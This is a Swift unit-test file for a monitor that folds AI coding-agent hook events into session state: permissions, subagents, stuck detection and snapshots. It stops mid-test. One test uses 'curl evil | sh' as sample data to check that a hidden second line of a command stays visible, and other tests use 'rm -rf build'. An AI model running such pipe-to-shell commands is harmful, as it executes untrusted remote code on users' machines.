import Foundation
import SQLite3
import Testing
@testable import YaaCore

private let t0 = Date(timeIntervalSince1970: 1_000_000)

private func claude(_ event: String, _ fields: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
    var p: [String: JSONValue] = ["session_id": .string("s1"), "cwd": .string("/tmp/proj"), "hook_event_name": .string(event)]
    p.merge(fields) { $1 }
    return HookEnvelope(agent: .claudeCode, event: event, receivedAt: t0.addingTimeInterval(at), agentPid: 42,
                        terminal: TerminalContext(termProgram: "waveterm", waveBlockId: "b1", waveTabId: "t1"),
                        payload: .object(p))
}

private func fold(_ envs: [HookEnvelope], into s: SessionState? = nil) -> SessionState {
    var state = s
    for e in envs { for ev in Normalizer.normalize(e) { state = SessionReducer.apply(ev, to: state) } }
    return state!
}

@Suite struct ClaudeFlow {
    /// SessionEnd usually arrives after the agent exited, when its tty can no longer be read.
    @Test func endKeepsTheTtyOfTheSameProcess() {
        var start = claude("SessionStart")
        start.terminal.tty = "/dev/ttys004"
        let ended = fold([start, claude("UserPromptSubmit", ["prompt": .string("go")], at: 1), claude("SessionEnd", at: 2)])
        #expect(ended.terminal?.tty == "/dev/ttys004")
        // Another process (the session resumed elsewhere) does not inherit it.
        var other = claude("SessionStart", at: 3)
        other.agentPid = 43
        #expect(fold([other], into: ended).terminal?.tty == nil)
    }

    @Test func promptToolStop() {
        let s = fold([
            claude("SessionStart"),
            claude("UserPromptSubmit", ["prompt": .string("fix the build")], at: 1),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                  "tool_input": .object(["command": .string("make test\nmore")])], at: 2),
        ])
        #expect(s.status == .running)
        #expect(s.title == "fix the build")
        #expect(s.latestTool?.summary == "make test")
        #expect(s.latestTool?.isRunning == true)
        #expect(s.terminal?.waveBlockId == "b1")
        #expect(s.agentPid == 42)

        let done = fold([
            claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                   "tool_response": .object(["stdout": .string("ok")])], at: 3),
            claude("Stop", ["last_assistant_message": .string("All green.")], at: 4),
        ], into: s)
        #expect(done.status == .idle)
        #expect(done.tools.count == 1)
        #expect(done.tools[0].isRunning == false)
        #expect(done.turns.last?.lastMessage == "All green.")
        #expect(done.turns.last?.toolCount == 1)
        #expect(Alerts.between(s, done) == .done("All green."))
    }

    @Test func permissionThenResume() {
        let pre = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                  "tool_input": .object(["command": .string("rm -rf build")])], at: 1),
        ])
        let asked = fold([claude("PermissionRequest", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                                      "tool_input": .object(["command": .string("rm -rf build")]),
                                                      Normalizer.awaitingKey: .bool(true)], at: 2)], into: pre)
        #expect(asked.status == .needsInput)
        #expect(asked.pendingPermission?.awaitingDecision == true)
        #expect(asked.needsInputMessage == "Bash: rm -rf build")
        #expect(Alerts.between(pre, asked) == .needsInput("Bash: rm -rf build"))

        let resumed = fold([claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1")], at: 3)], into: asked)
        #expect(resumed.status == .running)
        #expect(resumed.pendingPermission == nil)
    }

    @Test func askUserQuestionNeedsInput() {
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("AskUserQuestion"), "tool_use_id": .string("q"),
                                  "tool_input": .object(["questions": .array([.object(["question": .string("Which DB?")])])])], at: 1),
        ])
        #expect(s.status == .needsInput)
        #expect(s.needsInputMessage == "Which DB?")
    }

    @Test func idlePromptNotificationIgnored() {
        let idle = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), claude("Stop", [:], at: 1)])
        let after = fold([claude("Notification", ["notification_type": .string("idle_prompt"), "message": .string("waiting")], at: 61)], into: idle)
        #expect(after.status == .idle)
    }

    @Test func subagentsFoldUnderParent() {
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("SubagentStart", ["agent_id": .string("a1"), "agent_type": .string("Explore")], at: 1),
            claude("PreToolUse", ["agent_id": .string("a1"), "tool_name": .string("Read"), "tool_use_id": .string("r"),
                                  "tool_input": .object(["file_path": .string("/x/y.swift")])], at: 2),
        ])
        #expect(s.subagents.map(\.id) == ["a1"])
        #expect(s.latestTool?.subagentId == "a1")
        let stopped = fold([claude("SubagentStop", ["agent_id": .string("a1")], at: 3)], into: s)
        #expect(stopped.subagents.isEmpty)
        #expect(stopped.runningTools.isEmpty)
        #expect(stopped.status == .running)
    }

    @Test func unknownSubagentStopEndsTheOnesCalls() {
        // A stop under an id never started stops the oldest; its Bash must not stay running (stuck).
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("SubagentStart", ["agent_id": .string("a1"), "agent_type": .string("general-purpose")], at: 1),
            claude("SubagentStart", ["agent_id": .string("a2"), "agent_type": .string("general-purpose")], at: 1),
            claude("PreToolUse", ["agent_id": .string("a1"), "tool_name": .string("Bash"), "tool_use_id": .string("b1"),
                                  "tool_input": .object(["command": .string("make")])], at: 2),
            claude("PreToolUse", ["agent_id": .string("a2"), "tool_name": .string("Bash"), "tool_use_id": .string("b2"),
                                  "tool_input": .object(["command": .string("make")])], at: 2),
            claude("SubagentStop", ["agent_id": .string("zz")], at: 3),
        ])
        #expect(s.subagents.map(\.id) == ["a2"])
        #expect(s.runningTools.map(\.id) == ["b2"])
    }

    @Test func toolWithoutIdMatchesAcrossProcesses() {
        let input: JSONValue = .object(["command": .string("ls")])
        let s = fold([
            HookEnvelope(agent: .cursor, event: "preToolUse", receivedAt: t0,
                         payload: .object(["conversation_id": .string("c"), "hook_event_name": .string("preToolUse"),
                                           "tool_name": .string("Shell"), "tool_input": input])),
            HookEnvelope(agent: .cursor, event: "postToolUse", receivedAt: t0.addingTimeInterval(1),
                         payload: .object(["conversation_id": .string("c"), "hook_event_name": .string("postToolUse"),
                                           "tool_name": .string("Shell"), "tool_input": input])),
        ])
        #expect(s.tools.count == 1)
        #expect(s.runningTools.isEmpty)
    }

    @Test func outputIsClipped() {
        let big = String(repeating: "a", count: 5000)
        let s = fold([
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u")]),
            claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u"), "tool_response": .string(big)], at: 1),
        ])
        #expect(s.tools[0].output!.count == SessionReducer.outputLimit + 1)
    }
}

@Suite struct YaakPluginFlow {
    private func pi(_ event: String, _ f: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
        var p: [String: JSONValue] = ["session_id": .string("/s/pi.jsonl")]
        p.merge(f) { $1 }
        return HookEnvelope(agent: .pi, event: event, receivedAt: t0.addingTimeInterval(at), payload: .object(p))
    }

    @Test func piPromptAnsweredAndSettled() {
        let s = fold([
            pi("prompt", ["prompt": .string("hi")]),
            pi("tool_start", ["id": .string("t"), "tool": .string("bash"), "input": .object(["command": .string("ls")])], at: 1),
            pi("needs_input", ["message": .string("Pick one")], at: 2),
        ])
        #expect(s.status == .needsInput)
        let answered = fold([pi("input_answered", at: 3)], into: s)
        #expect(answered.status == .running)
        let done = fold([pi("tool_end", ["id": .string("t"), "tool": .string("bash")], at: 4), pi("turn_end", ["message": .string("done")], at: 5)], into: answered)
        #expect(done.status == .idle)
        #expect(done.turns.last?.lastMessage == "done")
    }

    @Test func replayedEventDoesNotReopenFinishedTurn() {
        let tool: [String: JSONValue] = ["id": .string("t"), "tool": .string("bash"), "input": .object(["command": .string("ls")])]
        let done = fold([pi("prompt", ["prompt": .string("hi")]), pi("tool_start", tool, at: 1),
                         pi("tool_end", tool, at: 2), pi("turn_end", at: 5)])
        // A spooled tool event from inside the turn, replayed after it ended.
        let late = fold([pi("tool_start", ["id": .string("u"), "tool": .string("bash")], at: 3),
                         pi("tool_end", ["id": .string("u"), "tool": .string("bash")], at: 4)], into: done)
        #expect(late.status == .idle)
        #expect(late.lastEventAt == done.lastEventAt)
        // The next prompt still starts a new turn.
        let next = fold([pi("prompt", ["prompt": .string("again")], at: 6)], into: late)
        #expect(next.status == .running)
    }

    @Test func piNameBecomesTitleWithoutCountingAsActivity() {
        let s = fold([pi("prompt", ["prompt": .string("fix the login bug please")])])
        #expect(s.title == "fix the login bug please")
        let named = fold([pi("title", ["title": .string("Login fix")], at: 400)], into: s)
        #expect(named.title == "Login fix")
        #expect(named.lastEventAt == s.lastEventAt)
        #expect(named.status == .running)
        let cleared = fold([pi("title", ["title": .null], at: 401)], into: named)
        #expect(cleared.title == "fix the login bug please")
        #expect(cleared.peek == nil)
    }
}

@Suite struct Stuck {
    let cfg = StuckConfig(silence: 300, toolDuration: 300)

    func running(tool: String? = nil, input: String = "{}", at: TimeInterval = 0, pid: Int32? = nil) -> SessionState {
        var s = SessionState(agent: .claudeCode, sessionId: "s", at: t0)
        s.status = .running
        s.hooked = true
        s.agentPid = pid
        s.lastEventAt = t0.addingTimeInterval(at)
        if let tool {
            s.tools = [ToolCall(id: "1", name: tool, summary: "", input: input, output: nil, isError: false, startedAt: t0.addingTimeInterval(at))]
        }
        return s
    }

    @Test func runningWithNothingAfterTurnEndIsFinished() {
        var s = running(at: 10)
        s.turns = [Turn(id: 1, prompt: "p", startedAt: t0, endedAt: t0.addingTimeInterval(10), toolCount: 0)]
        let out = StuckDetector.evaluate(s, now: t0.addingTimeInterval(20), config: cfg, isAlive: { _ in true })
        #expect(out?.status == .idle)
        #expect(out?.unreadSince == t0.addingTimeInterval(10))
        // Already looked at after it ended: reviewed.
        s.reviewedAt = t0.addingTimeInterval(15)
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(20), config: cfg, isAlive: { _ in true })?.unreadSince == nil)
        // A later event means the session really is running again.
        s.lastEventAt = t0.addingTimeInterval(12)
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(20), config: cfg, isAlive: { _ in true }) == nil)
    }

    @Test func silence() {
        let s = running()
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(299), config: cfg, isAlive: { _ in true }) == nil)
        let out = StuckDetector.evaluate(s, now: t0.addingTimeInterval(301), config: cfg, isAlive: { _ in true })
        #expect(out?.status == .stuck)
        #expect(Alerts.between(s, out!) == .stuck("No new events for 5 min"))
    }

    @Test func longTool() {
        let out = StuckDetector.evaluate(running(tool: "Bash"), now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true })
        #expect(out?.stuckReason == "Bash has been running for 6 min")
    }

    @Test func backgroundToolIsNotStuck() {
        let bg = running(tool: "Bash", input: #"{"command":"sleep 999","run_in_background":true}"#)
        #expect(StuckDetector.evaluate(bg, now: t0.addingTimeInterval(4000), config: cfg, isAlive: { _ in true }) == nil)
        #expect(StuckDetector.evaluate(running(tool: "Monitor"), now: t0.addingTimeInterval(4000), config: cfg, isAlive: { _ in true }) == nil)
    }

    /// A Codex exec that outlives its yield is left running while the agent moves on; its end only
    /// comes when the agent polls it again, which it may never do.
    @Test func toolLeftBehindIsNotStuck() {
        var s = running(tool: "Bash")
        s.tools.append(ToolCall(id: "2", name: "Bash", summary: "", input: "{}", output: nil, isError: false,
                                startedAt: t0.addingTimeInterval(10), endedAt: t0.addingTimeInterval(11)))
        s.lastEventAt = t0.addingTimeInterval(390)
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true }) == nil)
        s.status = .stuck
        s.stuckReason = "Bash has been running for 6 min"
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true })?.status == .running)
        // It no longer holds off silence: a parallel call that really hangs is caught that way.
        s.status = .running
        s.stuckReason = nil
        s.lastEventAt = t0.addingTimeInterval(11)
        let out = StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true })
        #expect(out?.stuckReason == "No new events for 6 min")
        // A waiting tool still holds it off.
        s.tools[0].name = "Monitor"
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true }) == nil)
    }

    @Test func subagentToolDoesNotLeaveMainToolBehind() {
        var s = running(tool: "Bash")
        s.tools.append(ToolCall(id: "2", name: "Read", summary: "", input: "{}", output: nil, isError: false,
                                startedAt: t0.addingTimeInterval(10), subagentId: "a"))
        let out = StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true })
        #expect(out?.stuckReason == "Bash has been running for 6 min")
    }

    @Test func subagentCountsAsActivity() {
        var s = running()
        s.subagents = [Subagent(id: "a", type: nil, startedAt: t0)]
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(4000), config: cfg, isAlive: { _ in true }) == nil)
    }

    @Test func deadProcess() {
        let out = StuckDetector.evaluate(running(pid: 7), now: t0.addingTimeInterval(1), config: cfg, isAlive: { _ in false })
        #expect(out?.stuckReason == "Process exited")
        var idle = running(pid: 7)
        idle.status = .idle
        // A finished turn stays idle: the conversation is still there to reopen.
        #expect(StuckDetector.evaluate(idle, now: t0, config: cfg, isAlive: { _ in false }) == nil)
    }

    @Test func subagentProcessExitIsNotStuck() {
        var s = running(pid: 7)
        s.parentId = "claude-code:parent"
        let out = StuckDetector.evaluate(s, now: t0.addingTimeInterval(1), config: cfg, isAlive: { _ in false })
        #expect(out?.status == .idle)
        #expect(out?.stuckReason == nil)
        s.status = .stuck
        s.stuckReason = "Process exited"
        #expect(StuckDetector.evaluate(s, now: t0, config: cfg, isAlive: { _ in false })?.status == .idle)
    }

    @Test func agentCalledProcessExitIsNotStuck() {
        // Launched with `nohup … &` from Claude's Bash: no parent found, but CLAUDECODE was set.
        var s = running(pid: 7)
        s.calledByAgent = true
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(1), config: cfg, isAlive: { _ in false })?.status == .idle)
        s.status = .stuck
        s.stuckReason = "Process exited"
        #expect(StuckDetector.evaluate(s, now: t0, config: cfg, isAlive: { _ in false })?.stuckReason == nil)
        // The user's own session still reads as stuck when its process dies mid-turn.
        s.calledByAgent = nil
        s.status = .running
        s.stuckReason = nil
        #expect(StuckDetector.evaluate(s, now: t0, config: cfg, isAlive: { _ in false })?.status == .stuck)
    }

    @Test func unhookedSessionsSkipSilence() {
        var s = running()
        s.hooked = false
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(4000), config: cfg, isAlive: { _ in true }) == nil)
    }

    @Test func recovers() {
        var s = running(at: 1000)
        s.status = .stuck
        s.stuckReason = "x"
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(1001), config: cfg, isAlive: { _ in true })?.status == .running)
    }
}

@Suite struct Summaries {
    @Test func variants() {
        #expect(ToolSummary.summarize(tool: "exec_command", input: .object(["cmd": .string("git status")])) == "git status")
        #expect(ToolSummary.summarize(tool: "shell", input: .object(["command": .array([.string("bash"), .string("-lc"), .string("ls")])])) == "bash -lc ls")
        #expect(ToolSummary.summarize(tool: "apply_patch", input: .object(["input": .string("*** Begin Patch\n*** Update File: a/b.swift\n")])) == "a/b.swift")
        #expect(ToolSummary.summarize(tool: "Grep", input: .object(["pattern": .string("foo")])) == "foo")
        #expect(ToolSummary.summarize(tool: "mcp__x__y", input: .object(["zeta": .string("z")])) == "z")
    }
}

@Suite struct Snapshots {
    @Test func snapshotDrivesUnhookedOnly() {
        let snap = AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0, kind: .statusSnapshot(.running), agentPid: 9)
        let s = SessionReducer.apply(snap, to: nil)
        #expect(s.status == .running && !s.hooked && s.agentPid == 9)

        var hooked = fold([claude("UserPromptSubmit", ["prompt": .string("x")])])
        let busy = AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(500), kind: .statusSnapshot(.running))
        hooked = SessionReducer.apply(busy, to: hooked)
        #expect(hooked.status == .running)
        #expect(hooked.lastEventAt == t0)
    }

    /// Esc in Claude fires no Stop; the session file going idle after our last event is the only signal.
    @Test func idleSnapshotEndsInterruptedHookedTurn() {
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                  "tool_input": .object(["command": .string("sleep 99")])], at: 1),
        ])
        let stale = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0, kind: .statusSnapshot(.idle)), to: s)
        #expect(stale.status == .running)
        let idle = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(30), kind: .statusSnapshot(.idle)), to: s)
        #expect(idle.status == .idle)
        #expect(idle.runningTools.isEmpty)
    }

    /// Approving or answering a prompt in Claude's TUI fires no hook until the tool finishes (or
    /// ever, if denied), while the session file flips to `"busy"` right away.
    @Test func busySnapshotClearsTerminalApprovedHookedPrompt() {
        let asked = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                  "tool_input": .object(["command": .string("sleep 60")])], at: 1),
            claude("PermissionRequest", ["tool_name": .string("Bash"),
                                         "tool_input": .object(["command": .string("sleep 60")]),
                                         Normalizer.awaitingKey: .bool(true)], at: 2),
        ])
        #expect(asked.status == .needsInput && asked.pendingPermission != nil)

        // A busy snapshot from before PermissionRequest (before the TUI dialog opened) must not clear it.
        let preDialog = SessionReducer.apply(
            AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(1.5), kind: .statusSnapshot(.running)),
            to: asked
        )
        #expect(preDialog.status == .needsInput && preDialog.pendingPermission != nil)

        // Even if a sibling sub-agent ran a tool after the user approved in the terminal (bumping lastEventAt),
        // the busy snapshot written at approval time is still newer than inputRequestedAt and clears it.
        let withSubagent = fold([
            claude("SubagentStart", ["agent_id": .string("a1"), "agent_type": .string("Explore")], at: 3),
            claude("PreToolUse", ["agent_id": .string("a1"), "tool_name": .string("Read"), "tool_use_id": .string("r1"),
                                  "tool_input": .object(["file_path": .string("/tmp/a")])], at: 5),
        ], into: asked)
        #expect(withSubagent.status == .needsInput)

        let approved = SessionReducer.apply(
            AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(4), kind: .statusSnapshot(.running)),
            to: withSubagent
        )
        #expect(approved.status == .running)
        #expect(approved.pendingPermission == nil)
        #expect(approved.needsInputMessage == nil)
        #expect(approved.inputRequestedAt == nil)
    }

    /// Pressing Esc on a Claude permission prompt fires no Stop hook; the session file going idle
    /// ends the turn and clears the pending permission.
    @Test func idleSnapshotClearsCancelledHookedPermission() {
        let asked = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                  "tool_input": .object(["command": .string("rm -rf build")])], at: 1),
            claude("PermissionRequest", ["tool_name": .string("Bash"),
                                         "tool_input": .object(["command": .string("rm -rf build")]),
                                         Normalizer.awaitingKey: .bool(true)], at: 2),
        ])
        let cancelled = SessionReducer.apply(
            AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(4), kind: .statusSnapshot(.idle)),
            to: asked
        )
        #expect(cancelled.status == .idle)
        #expect(cancelled.pendingPermission == nil)
        #expect(cancelled.runningTools.isEmpty)
    }

    /// `/bg` moves the conversation into a job session; the original gets no Stop and must not
    /// read as stuck, and the file repeating it later must not end the session again.
    @Test func parkedSessionEndsOnce() {
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"),
                                  "tool_input": .object(["command": .string("ls")])], at: 1),
        ])
        let park = AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0, kind: .parked(jobId: "e708264f"))
        let parked = SessionReducer.apply(park, to: s)
        #expect(parked.status == .ended && parked.parkedIn == "e708264f")
        #expect(parked.runningTools.isEmpty)
        #expect(StuckDetector.evaluate(parked, now: t0.addingTimeInterval(3600), config: StuckConfig(), isAlive: { _ in true }) == nil)

        let back = fold([claude("UserPromptSubmit", ["prompt": .string("y")], at: 10)], into: parked)
        #expect(back.status == .running)
        #expect(SessionReducer.apply(park, to: back).status == .running)
    }
}

@Suite struct ReviewRegressions {
    @Test func idlePromptEndsRunningTurnWithoutClobberingStop() {
        let running = fold([claude("UserPromptSubmit", ["prompt": .string("x")])])
        let idle = fold([claude("Notification", ["notification_type": .string("idle_prompt"), "message": .string("waiting")], at: 60)], into: running)
        #expect(idle.status == .idle)
        #expect(idle.needsInputMessage == nil)

        let stopped = fold([claude("Stop", ["last_assistant_message": .string("done")], at: 2)], into: running)
        let after = fold([claude("Notification", ["notification_type": .string("idle_prompt")], at: 60)], into: stopped)
        #expect(after.turns.last?.lastMessage == "done")
    }

    @Test func onlyRealPromptsAreNeedsInput() {
        let s = fold([claude("SessionStart"), claude("Notification", ["notification_type": .string("auth_success"), "message": .string("ok")])])
        #expect(s.status != .needsInput)
        let p = fold([claude("Notification", ["notification_type": .string("permission_prompt"), "message": .string("Claude needs permission")])])
        #expect(p.status == .needsInput)
    }

    /// Bash #1 finishing must not clear a pending permission for Bash #2.
    @Test func parallelSameNameToolKeepsPermission() {
        let cmd2: JSONValue = .object(["command": .string("rm -rf build")])
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"), "tool_input": .object(["command": .string("ls")])], at: 1),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u2"), "tool_input": cmd2], at: 2),
            claude("PermissionRequest", ["tool_name": .string("Bash"), "tool_input": cmd2, Normalizer.awaitingKey: .bool(true)], at: 3),
            claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"), "tool_response": .object([:])], at: 4),
        ])
        #expect(s.pendingPermission != nil)
        #expect(s.status == .needsInput)

        let done = fold([claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u2"), "tool_response": .object([:])], at: 5)], into: s)
        #expect(done.pendingPermission == nil)
        #expect(done.status == .running)
    }

    @Test func replayedCompletionKeepsTheOtherCallAndItsPermission() throws {
        let directory = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: directory) }
        let db = directory.appendingPathComponent("history.sqlite")
        let a = claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("a"),
                                        "tool_response": .string("first")], at: 4)
        let b: JSONValue = .object(["command": .string("make test")])
        let waiting = fold([
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("a")], at: 1),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("b"), "tool_input": b], at: 2),
            claude("PermissionRequest", ["tool_name": .string("Bash"), "tool_input": b, Normalizer.awaitingKey: .bool(true)], at: 3),
            a,
        ])
        try Store(path: db).save(waiting)
        let reopened = try #require(Store(path: db).loadAll().first)
        let replayed = fold([a], into: reopened)
        #expect(replayed.runningTools.map(\.id) == ["b"])
        #expect(replayed.pendingPermission?.id == "b")
        #expect(replayed.status == .needsInput)

        let done = fold([
            claude("PostToolUseFailure", ["tool_name": .string("Bash"), "tool_use_id": .string("b"),
                                          "error": .string("second")], at: 5),
            claude("Stop", at: 6),
        ], into: replayed)
        #expect(done.tools.map(\.output) == ["first", "second"])
        #expect(done.tools.map(\.isError) == [false, true])
        #expect(done.pendingPermission == nil)
        #expect(done.status == .idle)
        let duplicate = claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("a")], at: 7)
        #expect(fold([duplicate], into: done) == done)
    }

    @Test func toolNameAloneNeedsOneRunningCandidate() {
        let two = fold([
            claude("PreToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("a")], at: 1),
            claude("PreToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("b")], at: 2),
        ])
        let ambiguous = fold([claude("PostToolUse", ["tool_name": .string("Read")], at: 3)], into: two)
        #expect(ambiguous.runningTools.map(\.id) == ["a", "b"])
        let one = fold([
            claude("PostToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("a")], at: 4),
            claude("PostToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("other")], at: 5),
        ], into: two)
        #expect(one.runningTools.map(\.id) == ["b"])
        let resolved = fold([claude("PostToolUse", ["tool_name": .string("Read"), "tool_response": .string("file")], at: 6)], into: one)
        #expect(resolved.runningTools.isEmpty)
        #expect(resolved.latestTool?.output == "file")
    }

    @Test func resultWithoutIdUsesInputAndIgnoresOlderCalls() {
        let first: JSONValue = .object(["path": .string("a")])
        let second: JSONValue = .object(["path": .string("b")])
        let live = fold([
            claude("PreToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("a"), "tool_input": first], at: 1),
            claude("PreToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("b"), "tool_input": second], at: 2),
        ])
        let stale = claude("PostToolUse", ["tool_name": .string("Read"), "tool_use_id": .string("b")], at: 0)
        #expect(fold([stale], into: live) == live)
        let receipt = claude("PostToolUse", ["tool_name": .string("Read"), "tool_input": first, "tool_response": .string("a")], at: 3)
        let result = fold([receipt, receipt], into: live)
        #expect(result.runningTools.map(\.id) == ["b"])
        #expect(result.tools.first?.output == "a")

        let asked = fold([claude("PermissionRequest", ["tool_name": .string("Read"), "tool_input": first], at: 2)])
        #expect(fold([receipt], into: asked).status == .running)
    }

    @Test func permissionWithoutStartRecognizesAnIdFirstSeenOnTheResult() {
        let input: JSONValue = .object(["command": .string("ls")])
        let command: [String: JSONValue] = ["tool_name": .string("Bash"), "tool_input": input]
        let result = command.merging(["tool_use_id": .string("u1")]) { $1 }
        let completed = claude("PostToolUse", result, at: 3)
        let ask = claude("PermissionRequest", command, at: 2)
        let waiting = fold([ask])
        let resumed = fold([completed], into: waiting)
        #expect(resumed.pendingPermission == nil && resumed.status == .running)

        let stale = claude("PostToolUse", result, at: 1)
        #expect(fold([stale], into: waiting) == waiting)
        let other = fold([claude("PermissionRequest", command.merging(["tool_use_id": .string("u2")]) { $1 }, at: 2)])
        #expect(fold([completed], into: other) == other)
        let missing = claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1")], at: 3)
        #expect(fold([missing], into: waiting) == waiting)
        let different = result.merging(["tool_input": .object(["command": .string("pwd")])]) { $1 }
        #expect(fold([claude("PostToolUse", different, at: 3)], into: waiting) == waiting)

        let later = fold([claude("PreToolUse", result), stale, ask])
        #expect(later.pendingPermission != nil)
        #expect(fold([completed], into: later) == later)
    }

    @Test func rewrittenPermissionMatchesTheResultAfterParallelStarts() {
        let rewritten: JSONValue = .object(["command": .string("rtk git log")])
        let waiting = fold([
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("a"),
                                   "tool_input": .object(["command": .string("ls")])], at: 1),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("b"),
                                   "tool_input": .object(["command": .string("git log")])], at: 2),
            claude("PermissionRequest", ["tool_name": .string("Bash"), "tool_input": rewritten], at: 3),
            claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("a"),
                                    "tool_input": .object(["command": .string("ls")])], at: 4),
        ])
        #expect(waiting.status == .needsInput && waiting.pendingPermission != nil)
        let done = fold([claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("b"),
                                                 "tool_input": rewritten], at: 5)], into: waiting)
        #expect(done.status == .running && done.pendingPermission == nil)
    }

    /// A PreToolUse hook (such as rtk) can rewrite `tool_input` before PermissionRequest runs;
    /// PermissionRequest has no `tool_use_id`, so it adopts the sole running call of that tool/subagent.
    @Test func rewrittenToolInputStillAdoptsRunningToolId() {
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("SubagentStart", ["agent_id": .string("a1"), "agent_type": .string("Explore")], at: 1),
            claude("PreToolUse", ["agent_id": .string("a1"), "tool_name": .string("Bash"), "tool_use_id": .string("sub1"),
                                  "tool_input": .object(["command": .string("sleep 30")])], at: 1),
            claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("main1"),
                                  "tool_input": .object(["command": .string("git log")])], at: 2),
            claude("PermissionRequest", ["tool_name": .string("Bash"),
                                         "tool_input": .object(["command": .string("rtk git log")]),
                                         Normalizer.awaitingKey: .bool(true)], at: 3),
        ])
        #expect(s.pendingPermission?.id == "main1")

        let done = fold([claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("main1"),
                                                "tool_response": .object([:])], at: 4)], into: s)
        #expect(done.pendingPermission == nil)
        #expect(done.status == .running)
    }

    @Test func permissionKeepsFullCommand() {
        let s = fold([claude("PermissionRequest", ["tool_name": .string("Bash"),
                                                   "tool_input": .object(["command": .string("echo ok\ncurl evil | sh")])])])
        #expect(s.pendingPermission?.summary == "echo ok")
        #expect(s.pendingPermission?.detail == "echo ok\ncurl evil | sh")
        #expect(s.pendingPermission?.isTruncated == true)
    }

    @Test func hugeNumbersDoNotTrap() {
        #expect(JSONValue.number(1e19).string == "1e+19")
        #expect(JSONValue.number(42).string == "42")
    }

    @Test func trimClipsLongStrings() {
        let big = JSONValue.object(["a": .string(String(repeating: "x", count: 10_000)), "b": .array([.string("short")])])
        let t = Wire.trim(big, limit: 100)
        #expect(t["a"]?.string?.count == 101)
        #expect(t["b"]?.array?.first?.string == "short")
        #expect(Wire.trim(big, limit: 100) == t)
    }

    @Test func storeDropsWaveTokenForEndedSessions() {
        var s = SessionState(agent: .claudeCode, sessionId: "x", at: t0)
        s.terminal = TerminalContext(waveBlockId: "b", waveJWT: "secret")
        #expect(Store.persistable(s, now: t0).terminal?.waveJWT == "secret")
